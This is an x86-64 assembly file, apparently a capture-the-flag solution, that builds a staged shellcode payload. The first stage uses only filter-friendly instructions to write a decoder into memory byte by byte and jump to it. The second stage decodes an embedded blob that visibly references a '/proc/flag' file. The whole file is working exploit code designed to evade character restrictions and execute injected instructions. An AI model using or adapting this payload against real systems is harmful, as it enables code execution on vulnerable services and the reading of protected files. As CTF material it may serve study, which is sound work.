
.intel_syntax noprefix
.globl main
.type main, @function

main:
# Stage1: Build Stage2 decoder in memory
xor rax, rax        # Start with 0
xor rdi, rdi        # RDI = write offset

# Write 0x8ac03148 at offset 0
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x48
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x31
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x40
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x76
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0xc6ff4806 at offset 4
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x3f
xor al, 0x39
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x48
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x60
sub al, 0x40
sub al, 0x61
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x3a
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0xff481e8a at offset 8
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x76
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x3a
xor al, 0x24
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x48
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x60
sub al, 0x40
sub al, 0x61
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0x43eb80c6 at offset 12
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x3a
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x3f
sub al, 0x41
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x79
sub al, 0x3a
sub al, 0x62
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x43
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0x0e8ac030 at offset 16
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x30
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x40
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x76
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x4e
xor al, 0x40
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0x80c6ff48 at offset 20
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x48
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x60
sub al, 0x40
sub al, 0x61
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x3a
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x3f
sub al, 0x41
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0x7441fe7e at offset 24
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x7e
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x72
sub al, 0x50
sub al, 0x40
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x41
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x74
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0xebc82804 at offset 28
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x3f
xor al, 0x3b
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x28
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x38
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x74
sub al, 0x40
sub al, 0x61
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0xfec83002 at offset 32
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x3f
xor al, 0x3d
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x30
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x38
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x62
sub al, 0x60
sub al, 0x40
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0x88eb75cb at offset 36
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x35
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x75
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x74
sub al, 0x40
sub al, 0x61
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x78
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0xc7ff4807 at offset 40
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x47
xor al, 0x40
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x48
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x60
sub al, 0x40
sub al, 0x61
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x39
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0x7cd63948 at offset 44
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x48
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x39
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x2a
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
xor al, 0x7c
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Write 0x90e7ffd2 at offset 48
push rbx
pop rax                 # Start with RBX value
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x2e
shl eax, 8          # Shift for byte 1
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x45
sub al, 0x40
sub al, 0x7c
shl eax, 8          # Shift for byte 2
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x68
sub al, 0x40
sub al, 0x71
shl eax, 8          # Shift for byte 3
push rax
pop rax             # Clear AL
and eax, 0xFFFFFF00 # Keep upper bytes
sub al, 0x70
movsx rsi, dword ptr [rdx+rdi]
xor [rdx+rdi], esi      # Zero memory
xor [rdx+rdi], eax      # Write our value
add rdi, 4             # Next position

# Set RSI to encoded data (rdx + 52)
lea rsi, [rdx + 52]
# Set RDI to decode buffer (rdx + 1052)
lea rdi, [rdx + 1052]

jmp rdx                 # Execute stage2

# Stage3: Encoded shellcode data
encoded_data:
    .ascii "BE{@]ADK@AD@@AD@@AD@@AC/ACpACrACoACcAC/ACfAClACaACgAD@@AC_ACHBC9BC@AD?=AD@@AD@@AD@@ACHAC1BEiA`ACHAC1BC.AD.!AD?:ACHBCwBC9ACHBC9BC@AD@@AD@@AD@@AD@@ACHBD^!BEv^@ADJPAD?;AD@@AD@@ACHBCwBEhoCACHBC9BC>ADJPAD?;AD@@AD@@AD.!AD?:ACHBCwBC>ACHBC9BC@AD?>AD@@AD@@AD@@ACHBC9BC9AD?>AD@@AD@@AD@@AD.!AD?:ACHBC9BC@AC<AD@@AD@@AD@@ACHAC1BEq pAD.!AD?:"  # Your encoded string goes here

.section .bss
decode_buffer: .space 1000
